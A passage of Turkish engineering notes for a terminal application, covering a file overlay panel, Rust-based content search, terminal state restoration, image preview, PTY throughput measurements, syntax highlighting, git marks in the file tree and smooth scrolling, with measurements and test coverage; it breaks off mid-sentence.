**İstek:** "Klasörleri göster'e basınca açılıyor ve terminali sıkıştırıyor,
üstüne açılsın. Bir dosyayı seçersem yanına full width açılsın. Üstteki arama
dosyaları arıyor; dosyaların içinde metin araması da olmalı."

**Katman, sütun değil.** Panel ızgarada `files` sütunuydu; açılınca terminal
daralıyor, xterm yeniden ölçülüyor, PTY'ye yeni boyut gidiyor ve kabuk ekranı
yeniden çiziyordu. Şimdi `.main` içinde, terminal hücresinde (`grid-area:
terminal`) duran `.files-layer`; içeriği mutlak konumlu, yani hücrenin ölçüsüne
katkısı sıfır. Ölçüldü (tarayıcı düzeneği): terminal alanı 984×633, xterm
ekranı 948×611 — panel açıkken de, dosya açıkken de aynı. Katman
`pointer-events: none`; yalnızca sütun ve görüntüleyici olay alıyor, ağacın
sağında kalan terminal tıklanabilir. Sekme çubuğu, komut kutusu ve durum
çubuğu örtülmüyor (ağaçta Shift+tıklama yolu kutuya ekliyor). Sağ panel de
örtülmüyor: kullanıcının açtığı sabit bir panel; o açıkken görüntüleyici
terminalin genişliğini alıyor (dar kalırsa başlıkta boyut/klasör kap
sorgusuyla gizleniyor).

**Katman sırası.** Terminal alanı kendi bağlamını kurmuyor (`.terminal-area`
z-index'siz); içindeki arama çubuğu 20, bloklar 4. Panel 22: onların üstünde.
Öneri şeridi 20'den 24'e çıktı — panel açıkken yazılan komutun önerileri
görünmeli. Terminal alanına z-index verip yalıtmak DÜŞÜNÜLDÜ ve yapılmadı:
terminalin sağ tık menüsü (`.ctx-menu`, 300) o alanın İÇİNDE çiziliyor;
yalıtılsaydı menü ve arkasındaki tıklama kalkanı panelin altına düşerdi.

**Görüntüleyici yanda.** `ui.viewerPath` doluysa sütunun yanında
`.file-viewer-pane` (kalan bütün genişlik). "Geri" kalktı; başlıktaki × yalnızca
dosyayı kapatıyor. `key={viewerPath}`: başka dosyaya geçmek görüntüleyiciyi
baştan kuruyor — eskiden aynı yer yeniden kullanılınca kaydırma konumu önceki
dosyadan taşınırdı. Ağaçta açık dosya işaretli; `openFile` dosyanın EKSİK
dallarını `treeExpanded`a ekliyor (kökün altındaysa; hiçbiri eksik değilse
aynı dizi) ve satır bir kez görünür alana kaydırılıyor. Sütun genişliğinin
üst sınırı 900 → 600 (görüntüleyici artık sütunda değil) ve katmanda
`min(600px, 100% - 240px)`. Esc katman katman: arama → panel; düzenleme yazı
alanındaki Esc paneli kapatmıyor; panel kapanırken odak komut kutusuna ya da
terminale dönüyor. "Terminalde ara" açık bir dosya terminali örtüyorsa önce
paneli kapatıyor (yoksa çubuk panelin altında kalırdı).

**İçerik araması Rust'ta (`search.rs`).** Arayüze binlerce dosyanın içeriğini
taşımak yerine. Dosya listesi depoda `git ls-files -z --cached --others
--exclude-standard` (`.gitignore`a uyuyor, yeni bağımlılık yok); depo değilse,
git yoksa ya da liste boşsa (yok sayılan bir klasörün içindeyiz) `files::list`.
Git süreci AKITILARAK okunuyor: 20.000 dosyayı geçince, 4 sn dolunca ya da
arama iptal edilince öldürülüyor — ev klasörü "dotfiles" deposu olan
kullanıcıda `--others` bütün ev klasörünü yürüyebilir. Liste 5 sn önbellekte
(yazma soluğu); içerik her aramada diskten. Eşleştirici `regex` (tauri-utils
zaten aynı sürüme bağlıydı, yeni ağırlık değil): düz metin `regex::escape`,
varsayılan harf gözetmeyen, `multi_line` + `crlf`. Düz metinde dosyaya tek
tarama, eşleşmeler satırlarına dağıtılıyor; düzenli ifadede her satıra ayrı
(`\s` satır sonunu yakalayıp iki satıra yayılmasın, `(?-m)^` dosya başına
kilitlenmesin). Konumlar UTF-16 birimi (arayüz `slice` ile kesiyor; Türkçe
harf ve emoji testte). Dosyalar 8 iş parçacığına kadar paralel, ortak sayaçtan
alınıyor; 2000 satırı geçince yeni dosya alınmıyor, alınanlar bitiriliyor —
sonuç her koşuda aynı ilk 2000 satır. Sınırlar sonuçla geliyor ve arayüz
yazıyor: `truncated`, `files_capped`, `skipped_large` (2 MB), ikili (ilk 8 KB'ta
NUL, görüntüleyiciyle aynı karar). Ölçüldü (release, bu depo): ilk arama
~37 ms, önbellekli ~3 ms; 20.000 dosyalık git'siz bir klasörde ilk ~1,1 sn,
sonra ~170 ms.

**İptal.** Arayüz her aramaya kimlik veriyor (`Date.now()*1000 + sayaç` —
sayfa yenilenince sayaç sıfırlanıp Rust'ta süren eski bir aramayla
çakışmasın) ve yeni sorgu geldiği AN eskisini `search_text_cancel` ile
durduruyor; geç gelen sonuç yok sayılıyor. İptal Rust'ta aramanın kendisinden
önce işlenebiliyor (ayrı görevler): kimlik `early` kümesine yazılıyor, arama
hiç başlamıyor; küme 256'da temizleniyor.

**Arayüz.** Başlık çubuğundaki palet iki sekmeli (Dosya adı / Dosya içeriği,
JetBrains'in Search Everywhere'i gibi): kutu ve sorgu ortak, Tab değiştiriyor,
Enter o satırda açıyor, son sorgu seçili geri geliyor. Kısayol `textSearch`:
mac'te ⌘⇧F; Windows'ta Ctrl+Shift+F zaten "Terminalde ara" olduğu için
Ctrl+Shift+G. Seçenekler (Aa / tam sözcük / .*) palet ve sütunda ortak
(`ui.searchFlags`), tuşları VS Code'unki (Alt+C/W/R, mac'te ⌥⌘; harf `code`dan).
Sütunun aramasında Dosya / İçerik kipi; seçim listeyi kapatmıyor (eskiden
kapatıyordu, çünkü görüntüleyici aynı yeri paylaşıyordu). Sonuç listesi tek
bileşen (`TextResults`): palet ve sütun aynı işareti çiziyor.

**Doğrulama.** Rust: `search_tests.rs` (36 test: konumlar, kırpma, vekil
çifti, CRLF, tam sözcük, düzenli ifadenin satır satır uygulanması, iki yolun
aynı sonucu, sınır kararlılığı, git'in yok saydıkları, yok sayılan klasörde
yürüyüş, iptal). Arayüz: `textSearch.test.ts`, `filePalette.test.tsx`,
`fileOverlay.test.tsx`, `dirs.test.ts` (dallar), `fileViewer.test.tsx`
(satıra gitme), güncellenen `titlebar.test.tsx` / `fileSearch.test.tsx` /
`treeCollapse.test.tsx`. Gözle: scratchpad Vite + sahte IPC (deponun gerçek
kaynakları sahte dosya sistemi), Chromium ve ekran dışı WKWebView, koyu ve açık
tema, sağ panel açıkken. Tuzak: ekran dışı WKWebView'de CSS animasyonu
ilerlemiyor — panelin açılış animasyonu ilk karede (opaklık 0) kalıp paneli
görünmez gösterdi; görüntüden önce animasyonları kapat.

### 1.26 Geri yüklenen ekran kabuğu tam ekran programın kiplerinde bırakıyordu

**Bildirilen:** Claude Code tam ekran açıkken uygulama yeniden başladı (kabuk
SIGHUP aldı). Geri gelen sekmede komut kutusu yoktu; fare oynadıkça isteme
`^[[<35;12;1M`, pencereye dönünce `^[[I` yazılıyordu. "Yeniden başlat"
düzeltmiyordu.

**Kök neden.** `serialize()` seçeneksiz çağrılıyordu ve xterm'in serialize
eklentisi o zaman ikincil ekranı (`?1049h` + son kare) ve kipleri (fare izleme,
odak, uygulama tuşları, bracketed paste) de yazıyor. Geri yükleme bunları yeni
terminale uyguluyordu: kabuk ikincil ekranda doğuyor — komut kutusu orada
bilerek kapalı (`resolveInputMode`) — ve terminal fare / odak raporlarını
kabuğa girdi diye gönderiyordu. Diskteki iki kayıtta `?1049h`, `?1003h`,
`?1004h` sayıldı. Eklenti SGR kodlamasını (`?1006h`) yazmadığı için geri
yüklemeden sonra raporlar X10 biçimine döndü (`[ZZYZ…`). "Yeniden başlat" ekranı
aynı yoldan kaydedip geri yüklediği için durum kendini taşıyordu.

**Çözüm.** Kayıt `excludeModes` + `excludeAltBuffer` ile; tam ekran programın
son karesi, program artık çalışmadığı için zaten yanıltıcı. Düzeltmeden önce
yazılmış dosyalar için geri yüklemenin ardından `RESTORE_RESET`: `?1047l` (ana
ekrana dön, `?1049l`in aksine imleci geri yükleme), DECSTR, fare izleme ve SGR
kodlaması kapalı. Sıfırlama tek başına yetmiyordu: eski kayıttaki `?1004h`
yazıldığı AN xterm odağı bildiriyor (`ESC [ O`) ve rapor sıfırlamadan önce
`ptyWrite`a gidiyordu (düzenekte görüldü). Kabuk o an yok, Rust yazmayı
düşürüyor; ama yeniden başlatmada aynı kimlikle doğan kabuğa ulaşmaması IPC
sırasına kalıyordu. Kayıt yazılırken (`restoring`) terminalin yanıtları
yutuluyor.

**Açık uç.** Uygulama açıkken tam ekran bir program çökerse ya da öldürülürse
kipler canlı terminalde kalıyor; kurtarma artık "Yeniden başlat". İstemde (OSC
133;D) kendiliğinden sıfırlamak düşünüldü, Windows'ta denenmeden yapılmadı.

**Doğrulama.** `TerminalSession.test.ts` › "geri yüklenen ekran": eski biçimli
kayıttan sonra ana ekran, varsayılan kipler, kutunun açılma koşulu
(`atPrompt`, `altScreen`) ve kabuğa odak raporu gitmemesi; kayıtta ikincil
ekran ve kip dizisi yok. Mutasyonla sınandı: düzeltmesiz ikisi, sıfırlamasız,
kayıt seçeneksiz ve kapısız hâlde ilgili olan düşüyor. Uçtan uca: scratchpad
düzeneğinde eski biçimli kaydı geri yükleyip fareyi gezdirmek ve odağı
değiştirmek (ekran dışı WKWebView); kutu açık, kabuğa hiçbir şey yazılmadı.

### 1.27 Dosya panelinde görsel önizlemesi

**İstek:** "Dosyalardan png tıkladığımda görsel olarak göremiyorum." Görüntüleyici
her dosyayı metin olarak okuyup PNG'ye (ilk 8 KB'ta NUL) "ikili dosya" diyordu.

**Karar uzantıdan** (`lib/images.ts`): dosyayı okumadan hangi görüntüleyicinin
açılacağı bilinmeli. PNG, JPEG, GIF, WebP, AVIF, BMP, ICO, SVG; TIFF ve HEIC
listede ama yalnızca WebKit'te çiziliyor — WebView2'de `<img>` hata veriyor ve
"biçim desteklenmiyor olabilir" deniyor, boş alan kalmıyor.

**Neden `data:` adresi.** CSP (`tauri.conf.json`) görsellere `'self'`, `asset:`
ve `data:` dışında kaynak tanımıyor: `blob:` geliştirmede (Vite'ta CSP yok)
çalışıp ÜRETİMDE boş çıkardı. Varlık protokolü (`asset:`) için hem yapılandırma
hem Cargo özelliği gerekirdi ve kapsamı bütün disk olurdu. Yeni komut
`read_image_file` (`files::read_image`) dosyayı base64 veriyor, 20 MB sınırıyla
(`too-large:<bayt>`, arayüz boyutla söylüyor); `async` + `spawn_blocking`.
CSP'deki `data:` izni testle bağlı (`imageViewer.test.tsx`): düşerse yalnızca
kurulu sürümde görülen bir hata olurdu.

**Görüntüleyici** (`ImageViewer`): varsayılan sığdır ama BÜYÜTMEDEN (`max-*`;
`width: 100%` simgeyi bulanıklaştırırdı — kuralı kaynak testi tutuyor). Ölçek
`ResizeObserver` ile alanın ölçüsünden; görsele ya da düğmeye tıklamak gerçek
boyut ↔ sığdır. Görsel zaten sığıyorsa düğme yok. Saydamlık dama zeminde,
görselin kenarı ince çerçeveyle. SVG: önizleme varsayılan, `</>` kaynağa geçiyor
(metin görüntüleyicisi, düzenlenebilir); seçim dosyaya VE gidişe (`seq`) bağlı,
içerik aramasından yeni bir eşleşme yine kaynağı açıyor.

**Doğrulama.** Rust `files_tests.rs` (bayt bayt geri dönüş, sınırın tam kendisi,
klasör/olmayan dosya, alan adları). Arayüz `images.test.ts`,
`imageViewer.test.tsx` (`data:` adresi, %50 ölçek ve geçiş, küçük görselin
büyütülmemesi, büyük/bozuk görsel uyarıları, ağaçtan PNG, SVG önizleme ↔ kaynak,
aramadan SVG). Gözle: düzenekte deponun gerçek simgeleri (`src-tauri/icons`),
ekran dışı WKWebView, geniş ve dar pencere.

---

### 1.28 PTY çıktı hızı: tavan çekirdekte

**Soru.** `yes | head -c 30000000` N-Terminal'de 16 s (1,9 MB/s) sürüyor;
10 MB'lik tek bir satır 0,4 s. Satır ağırlıklı çıktı neden yavaş?

**Ölçüldü (10 Ekim 2026, macOS, Apple Silicon).** Üç katman ayrı ayrı:

| Yol | 30 MB `yes` (15 M satır) | 10 MB tek satır |
|---|---|---|
| Uygulama, Tauri olayı (base64 + JSON) | 16,0 s | 0,39 s |
| Uygulama, `ipc::Channel` (ham bayt) | 15,9 s | 0,37 s |
| Uygulama, Channel + 40 ms'lik ağır akış penceresi | 16,0 s | 0,38 s |
| Yalın Python okuyucu (`pty.fork` + `os.read`, arayüz yok) | 14,6 s | 0,38 s |
| xterm tek başına, WKWebView (IPC yok) | 5,4 s | 0,62 s |
| xterm tek başına, Chromium | 4,0 s | 0,46 s |

Python okuyucusu 9,3 milyon okuma yaptı, ortalama 4 bayt; `stty raw` ile
(OPOST kapalı) 2 baytlık okumalar ve aynı süre. Çekirdek PTY'si çıktıyı
**satır başına** teslim ediyor; okuyucu ne kadar hızlı olursa olsun kuyrukta
o anda bir satır var. Küçük okumadan sonra 0,2 ms beklemek okuma sayısını
50 bine indirdi ama süreyi değiştirmedi (12,9 s): hız okuma sayısıyla değil
yazanın satır başına engellenmesiyle sınırlı. Tavan ~1 milyon satır/s ve
uygulamanın dışında.

**Kararlar.** PTY çıktısı Tauri olayı yerine `tauri::ipc::Channel` ile taşınıyor
(bayt başına üç kopya kalktı, "dinleyici spawn'dan sonra kuruldu" yarışı
yapısal olarak yok; bkz. `pty::DataChannel`). Birleştirme penceresini ağır
akışta uzatmak denendi ve kazanç getirmediği için geri alındı. Teşhis sondası
pencere odaksızken duruyor: boşta %4-6 CPU'nun kaynağı kesintisiz rAF
döngüsünün ekran bağlantısını uyanık tutmasıydı; odaksızda şimdi %0,5.

**Tekrar ölçmek.** Ölçüm komutunu açılışta koşturan bir `custom` profil
(`/bin/sh -c "( time yes | head -c 30000000 ) 2> /tmp/t1.txt; exec zsh"`)
ve `NTERMINAL_DATA_DIR` ile izole örnek; `time` çıktısı dosyada. Yalın
okuyucu için `python3 -c` ile `pty.fork` döngüsü. xterm tek başına için
tarayıcı düzeneği (sahte IPC) ve ekran dışı/görünür WKWebView aracı
(`callAsyncJavaScript`; görünmez pencerede zamanlayıcılar kısılıyor, ölçüm
için pencere ekranda olmalı).

---

### 1.29 Dosya görüntüleyicisinde sözdizimi renklendirmesi

**İstek:** "Dosyaları açtığımda kodları renkli göstermek mümkün mü? VS Code'da,
IntelliJ'de, WebStorm'da nasıl oluyorsa öyle bir şey istiyorum." Önceki karar
"renklendirici yok"tu (onlarca gramer, yüzlerce KB; §1.23, §2.7).

**Gramerler VS Code'un kendileri** (Shiki 4.4.3: `@shikijs/primitive`,
`@shikijs/engine-javascript`, `@shikijs/langs`). Hafif bir sözcükçü (yorum,
dize, sayı, anahtar sözcük) istenen "IDE gibi"yi vermezdi: işlev, tür, özellik,
parametre, etiket, öznitelik ayrımları gramerden geliyor. ~80 dil, dosya
adından ([`syntaxLanguages.ts`](src/lib/syntaxLanguages.ts)); tanınmayan dosya
düz kalıyor.

**Renk temadan, belirteç sınıf.** Shiki'ye verilen "tema" renk değil ~30
sınıfı kodluyor ([`syntaxScopes.ts`](src/lib/syntaxScopes.ts), kurallar
Dark+'tan). Renk `--syn-*` değişkenlerinde: her uygulama teması geldiği editör
temasının paletini taşıyor (`themes.ts` › `SYNTAX`: GitHub Koyu/Açık, One Dark,
Solarized, Dark+) ve görüntüleyicinin zeminine göre `ensureContrast`tan geçiyor.
Tema değişince belge yeniden renklendirilmiyor.

**Ayrı iş parçacığında** ([`syntax.worker.ts`](src/lib/syntax.worker.ts)).
ÖLÇÜLDÜ (Node 24): JS düzenli ifade motorunda `DiffWindow.tsx` (1.570 satır)
600 ms; ilk açılışta, ifadeler derlenirken tek satır 175 ms. Oniguruma'nın WASM
motoru altı kat hızlı ama CSP (`script-src 'self'`) WASM derlemeyi kapatıyor;
CSP gevşetilmedi, iş ana pencereden çıktı. Her satırın bitiş durumu saklanıyor
([`syntaxDocument.ts`](src/lib/syntaxDocument.ts)): düzenlemede yalnızca
değişen satırdan, durum eskisine kavuşana kadar. Gramerler ayrı parçalar,
yalnızca o dilde dosya açılınca yükleniyor (TS 181 KB, C++ 797 KB).

**Düzenlerken** yazı alanının harfleri saydam, altında aynı metnin renkli
katmanı (`SyntaxText.tsx` › `CodeLayer`) — komut satırının yolu. Yazılan
satırın renkleri iş parçacığını beklemiyor (`carryTokens`); geciken yanıt
düzenleme kaydından geçip yerine oturuyor (`mapLine`). Katman 64 satırlık
dilimler, her dilim AYRI blok. ÖLÇÜLDÜ (geliştirme yapısı, harften ekrana):
tek `pre`de 1.570 satırda 46 ms, 7.940 satırda 120 ms; dilimli ve bloklu 20 ve
34 ms (renksiz yazı alanı 15 ve 23).

**Yolda bulunan eski hata: düzenlerken son satırlar görünmüyordu.** 7.940
satırlık dosyada son 11 satırın metni yoktu, numaraları vardı. `line-height:
1.55` 12.38px yazıda 19.1958px; tarayıcı satır kutularını 19.2031'e, yazı
alanının boyunu veren `1lh`yi 19.1719'a yuvarlıyor ve yazı alanı içeriğinden
229px kısa kalıyordu. `.viewer-edit` ve `.viewer-code` artık
`round(1.55em, 1px)` (emsali `.diff-text`).

**Satırın süre sınırı deneme başına 500 ms; dolarsa ilerledikçe yeniden.**
100 ms'lik sınırla soğuk motorda ilk dosyanın ilk satırı yarıda kesiliyordu:
süreye ifadelerin derlenmesi de giriyor (testte yakalandı). Tek yeniden deneme
de yük altında yetmedi (2026-10-13; `syntax.test.ts` tam takımda 3 koşunun
1'inde düştü): tam takım koşarken TypeScript'in soğuk ilk satırı ilk denemede
535–544 ms'de kesildi, yeniden deneme bir koşuda 504 ms'de yine; satırın
`return`den sonrası düz kaldı. Artık süresi dolan satır, her deneme öncekinden
ileri gittikçe en çok 8 kez deneniyor (`LINE_ATTEMPTS`). İleri: son belirteç
daha ileride ya da aynı yerde ama durum değişmiş. Yalnızca belirtece bakmak
yetmiyor, TS satırının 30 tarama adımının 10'u yalnızca durumu değiştiriyor.
Yerinde sayan ya da geri kalan deneme ağır bir satır: en ileri giden tutulup
bırakılıyor, maliyeti eskisi gibi iki deneme. Yük çok ağırsa yine yarım
kalabilir (C++'ın ilk satırı tam takımda iki denemede de ilerlemedi). Testler
sınırı kaldırıyor (`SyntaxDocument`un son argümanı, `createSyntaxService`in
üçüncüsü); davranışın kendisi sahte gramerle sınanıyor, sekiz mutasyonun
sekizi yakalandı.

**Doğrulama.** [`syntax.test.ts`](src/lib/syntax.test.ts): kapsamdan sınıfa
(TS, JSON, YAML, CSS, Markdown, PowerShell, Python), her gramerin JS motorunda
yüklenmesi, 400 rastgele düzenlemeden sonra artımlı = baştan renklendirme,
geciken yanıtın kayması, renk taşıma. `syntaxViewer.test.tsx`: okuma ve
düzenlemede sınıflar, katmanın yazı alanıyla aynı metni çizmesi (dilim
sınırları dahil), tanınmayan dosya, renklendiricinin hiç olmaması.
`surfaceContrast.test.ts` › "kod renkleri": beş temada her tür ≥ 4.5, temel
türler ayrık. Üç mutasyonun üçü yakalandı (ilk turda "satır silinince alttaki
satırı kirlet" kaçtı: rastgele düzenlemeler bütün bir satırı neredeyse hiç
silmiyordu; hedefli test ve üretece satır silme eklendi). Gözle (ayrı veri
klasörlü örnek, CDP 9334): beş tema; yazı alanının harfleri kırmızıya boyanıp
katmanın üstüne bindirildi, 7.940 satırın sonuna kadar örtüşüyor. Üretim yapısı uygulamanın CSP başlığıyla sunulup iş
parçacığı Chromium'da koşturuldu: ihlal yok, TS 0,3 sn, C++ 1,4 sn.

---

### 1.30 Fark penceresinde sözdizimi renklendirmesi

**İstek:** "Fark penceresine de renklendirmeyi ekle." (§2.7'nin açık ucuydu.)

**İki taraf iki AYRI belge** (`DiffWindow` › `syntax1` / `syntax2`, §1.29'un
oturumları): eski sürümde açık kalmış bir yorum yenisinde kapanmış olabilir,
durumlar karışmamalı. Yeniden adlandırılan dosyada solun dili eski adından.
Tek taraflı dosyanın (yeni / silinmiş) satırları artık önbellekte; eskiden her
çizimde (kaydırmada da) yeniden bölünüyordu.

**Sözcük farkı ile renk iç içe** (`DiffPanes` › `renderSegments`): değişen
sözcüğün zemini (`dw-frag`) DIŞTA, belirteç renkleri içte; belirteç parçanın
sınırında bölünüyor. Biri öbürünü silseydi ya fark ya renk kaybolurdu.

**Düzenlerken ilişki ters** (`.dw-pane.editable.syntax`): eskiden harfleri
yazı alanı, zemini satırlar çiziyordu; renkliyken harfleri de SATIRLAR çiziyor,
yazı alanı saydam, imleç ve seçim onun. Burada satır yüksekliği zaten tam
piksel ve fark her tuşta eşzamanlı hesaplanıyor, satırlar yazı alanıyla aynı
çizimde geliyor. Seçim IntelliJ'in renginde ama %70 saydam (renkli harfler
altından görünsün).

**Renkler fark zemininde en az 3:1** (`themes.ts` › `diffSyntaxVariables`).
ÖLÇÜLDÜ: düz zemine göre ayarlı renkler eklenen bloğun ve değişen sözcüğün tam
renkli zemininde 1.97'ye kadar düşüyordu (Windows Terminal / Dark+, mavi
"değişti" zemininde `#808080` ayraçlar). 4.5 istemek GitHub Koyu'nun yorum
grisini `#c4c9cd`ye çekip düz metinle karşıtlığını 2.60'tan 1.41'e indiriyordu
(yorum artık soluk görünmüyordu); 3:1 açık temalarda hiçbir rengi değiştirmiyor.
Fark zeminlerinin JS kopyası (`DIFF_LINE_COLORS`) `diffWindow.css`le testle bağlı.

**Doğrulama.** `diffSyntax.test.tsx` (yan yana, birleşik, yeni dosyada
düzenleme, tanınmayan dosya), `surfaceContrast.test.ts` › "fark penceresinde".
Gözle (CDP 9334, karalama deposu — fark penceresi yazdığını 400 ms sonra
kaydediyor): iki taraf, birleşik görünüm, açık tema; `/* ` yazınca alttaki
satırlar yoruma dönüyor; yazı alanının harfleri kırmızıya boyanıp bindirildi,
renkli satırlarla örtüşüyor.

---

### 1.31 Dosya ağacında değişen dosyalar

**İstek:** "Dosyalar kısmında değişiklik olan dosyaları da anlamalıyım."

**Karar** (`lib/treeMarks.ts`): değişen dosyanın adı Değişiklikler listesinin
renginde (değişti `--warn`, yeni / takip edilmeyen / yeniden adlandırılan
`--ok`) ve sağında aynı simge (`GitMark`, Ctrl+P paletinden `gitLabel.tsx`e
taşındı); içinde değişiklik olan klasörün sağında aynı renkte nokta — klasör
kapalıyken de görünüyor. Klasörde "değişti" baskın: yeşil ancak yalnızca yeni
dosyalar varsa. Silinen dosya ağaçta yok ama klasörünü sarıya çeviriyor. Renk
satıra değil ADA veriliyor: açık dosyanın satırı (`.on`) kendi rengini koysa
da durum görünsün.

Git yolları depo köküne, ağaç sekmenin dizinine göre (`changedInDir` ile aynı
çözüm); ağacın dışındaki değişiklik düşüyor. İşaretler değişikliklerin
METNİNE bağlı hesaplanıyor: yoklama aynı içeriği yeni nesneyle yazıyor.

**Kayıttan sonra tazeleme** (`FileViewer` › `gitChanged`): `pollGit` yalnızca
HEAD'e ve indekse bakıyor, çalışma ağacındaki yazmayı görmüyor; görüntüleyicide
kaydedilen dosya bir sonraki odak dönüşüne kadar işaretsiz kalırdı. ÖLÇÜLDÜ:
kayıttan sonra ağaçta "değişti" 189 ms'de, pencere odağı hiç değişmeden.

**Doğrulama.** `treeMarks.test.ts` (alt dizindeki sekme, dışarıda kalan,
yeni / değişen baskınlığı, silinen, yeniden adlandırılan), `treeGit.test.tsx`
(renk ve simge, kapalı klasörde nokta, açık klasörde yalnızca değişen,
commit sonrası temizlenme). Gözle (CDP 9334): bu depoda `src`, `lib`,
`components` noktalı, takip edilmeyen dosyalar yeşil, değişen `themes.ts` sarı.

### 1.32 Tekerlekle kaydırma karelere yayılıyor

**İstek:** "Terminalde çok fazla geçmiş olduğunda scroll ederek geriye bakmak
istediğimizde takılmalar oluyor ayrıca smooth değil."

**Ölçüldü (13 Ekim 2026, Windows, Intel UHD, 60 Hz; ayrı veri klasörlü
geliştirme örneği, CDP 9335, 10.000 satırlık tampon, tekerlek CDP'den).** Ana
iş parçacığı takılmıyordu: kaydırma boyunca kare p99 17 ms, uzun görev yok —
URL'li geçmişte, hiç çizilmemiş renkli geçmişte (doku atlası soğuk) ve arka
plan sekmesine çıktı akarken de. Takılan HAREKETİN BİÇİMİYDİ: xterm 6 bir
çentiği (50 px ≈ 3 satır) tek karede uyguluyor. Saniyede 10 çentikte 40 çentik
→ 38 kare 3 satırlık sıçrama + 195 kare hiç kıpırdamama (en uzun durma 6 kare).

**Denenen ve atılan: xterm'in `smoothScrollDuration`ı.** Görüntüyü düzeltiyor
(aynı sürüşte kare başına 1 satır) ama kaydırma tamponu DOLUYKEN çıktı akarsa
bozuluyor: her yeni satırda xterm görünümü bir satır geri çekiyor
(`BufferService.scroll`), `Viewport._sync` kaydırma öğesine anında yazıyor ve
süren animasyon iptal oluyor. 40 çentikte beklenen ~118 satırın ~53'ü kaydı;
`scrollToBottom()` da animasyonlu olduğu için "Aşağı in" en alta varamadı.

**Karar** (`lib/wheelScroll.ts`, bağlantısı `TerminalSession.handleWheel`):
tekerlek ana tamponda kapsayıcının yakalama evresinde alınıyor, mesafe VS
Code'un formülüyle aynı hesaplanıyor (hız değişmesin) ve kalan satır sayısı
karelere yayılıyor — kare başına kalanın %25'i, en az yarım satır. Bir çentik
1., 3. ve 5. karede birer satır; sürekli dönen tekerlekte görünüm her karede
1-2 satır. Konum değil KALAN tutuluyor ve her karede o anki görünüme
uygulanıyor; akan çıktı onu bozamıyor. İkincil ekran (vim, less), fareyi
isteyen program, Ctrl/Shift ve "animasyonları azalt" xterm'e bırakılıyor.
Bekleyen hareket "Aşağı in", terminale yazmak, fareye basmak, gizlenmek ve
ikincil ekrana geçişle kesiliyor.

**Sonuç (aynı düzenek).** 10 çentik/s: 118 kare 1 satırlık adım, en uzun durma
2 kare, toplam 118 satır (eskisiyle aynı). 25 çentik/s: 135 kare 1, 43 kare 2
satır, 10 boş kare. Dolu tampon + akan çıktı: tekerleğin 118 satırının tamamı
kaydı, "Aşağı in" en altta. Kare p99 16,9 ms; uygulamanın kendi kodu kare
başına ~0,3 ms. `less` içinde tekerlek eskisi gibi ok tuşuna çevriliyor.

**Doğrulama.** `wheelScroll.test.ts` (mesafe eşitliği, kare dağılımı, kesir
taşıma, yön değişimi, tavan, 144 Hz), `wheelSmooth.test.ts` (oturum yalnızca
ana tamponda yakalıyor; ikincil ekran, fare kipi, Ctrl/Shift xterm'e; "Aşağı
in" ve yazı bekleyeni kesiyor). İkinci dosya mutasyonla denendi: devralma
koşulları ya da kesme kaldırılınca testler düşüyor.

### 1.33 Tam ekran programda "Önceki oturum burada bitti" sabit kalıyordu

**Bildirilen (macOS):** "Önceki oturum" şeridi ekranın ortasında `fixed` gibi
duruyor, kaydırınca yerinden oynamıyor.

**Kök neden.** Blok katmanının çizdiği her şey (ayıraç, blok şeritleri,
rozetler) ANA tamponun işaretçilerine bağlı; ekrandaki satırı ise ETKİN
tamponun görünüm başından (`viewportY`) çıkarıyordu. İkincil ekranda (vim,
less, tam ekran Claude Code) görünüm başı hep 0: ana tampondaki 19. satır
programın 19. satırına çiziliyor ve program ne kaydırırsa kaydırsın orada
kalıyordu. Ana tamponda ayıraç kaydırmayı doğru izliyor (Windows'ta tekerlekle
ve "animasyonları azalt" yoluyla ölçüldü, beklenen ve çizilen satır her adımda
eşit). macOS'ta görünmesi zsh'ta istemin dibe itilmemesinden: kısa bir ekran
geri yüklenince ayıracın satır numarası ekran boyundan küçük kalıyor. Windows'ta
istem dipte, numara ekranı aşıyordu (41 satırda 44) ve ayıraç gizli kalıyordu.
"İstem dipte" kapatılınca Windows'ta da üretildi: Git'in `vim`inde şerit 5.
satıra çizildi, önceki komutun şeridi ve "31 sn 141" rozeti vim'in metninin
üstüne bindi.

**Çözüm.** İkincil ekranda katman hiçbir şey çizmiyor
(`TerminalSession.altScreenActive`, `TerminalBlocks`); xterm kendi
dekorasyonlarını da orada gizliyor. İşaretçilere dokunulmuyor, ana ekrana
dönünce her şey yerinde. Geçişte katmanın yeniden çizimini xterm'in tampon
değişiminde yaydığı kaydırma olayı getiriyor (`BufferService`), ayrı bir
tetikleyici gerekmedi.

**Doğrulama.** `restoreDivider.test.tsx` (ikincil ekranda ayıraç ve blok yok;
ana ekranda aynı blok çiziliyor), `TerminalSession.test.ts` › "ikincil ekran
ve blok katmanı" (geçişte ve dönüşte katman tazeleniyor, ayıraç satırı
korunuyor). Mutasyonla: kapı kaldırılınca ilk ikisi, kaydırma olayındaki
tazeleme kaldırılınca üçüncüsü düşüyor. Uçtan uca (ayrı veri klasörlü
geliştirme örneği, CDP 9333): 18 satırlık kayıtla açılışta ayıraç 19. satırda;
`vim` açıkken katman yok, çıkınca ayıraç yerinde.

**Görüldü, araştırılmadı (Windows).** `vim`den çıkınca geri yüklenen satırlar
ekrandan siliniyor, ayıraç boş alanın altında kalıyor. Büyük olasılıkla ConPTY
ana ekrana dönerken kendi tamponunu yeniden boyuyor; geri yüklenen satırları
yalnızca xterm biliyor. Gerçek PTY'de (macOS) beklenmiyor.

### 1.34 Tam ekran programda kutu kayboluyordu: tuş çubuğu

**Bildirilen:** "`git pull` dediğimde bir sürü dosya geliyor ve komut yazın
kısmında değil üst kısımda `:q!` yazmak gerekiyor. Her şey komut yazın
kısmında olmalı."

**Zincir.** `git pull` birleştirme commit'i oluşturunca git mesaj için
düzenleyiciyi açıyor (sıra `GIT_EDITOR` > `core.editor` > `VISUAL` > `EDITOR`
> `vi`; birleştirmede varsayılan açık). vim ikincil ekrana geçiyor,
`resolveInputMode` `raw` dönüyordu ve kutu hiç çizilmiyordu: yazılan yer yer
değiştiriyor, vim'den nasıl çıkılacağını kimse söylemiyordu. Yan etki: giriş
satırı 0'a inip terminal büyüyordu, programa girişte ve çıkışta birer SIGWINCH.

**Bugünkü hâl: dördüncü kip, `keys`.** İkincil ekranda (entegrasyon ve ayar
açıkken) kutunun yerinde aynı yükseklikte bir çubuk (`KeyBar`): programın adı,
"Tuşlar doğrudan programa gidiyor", bilinen programlar için tek tık eylemler
([`keyPrograms.ts`](src/lib/keyPrograms.ts): vim `ESC :wq ⏎` / `ESC :q! ⏎`,
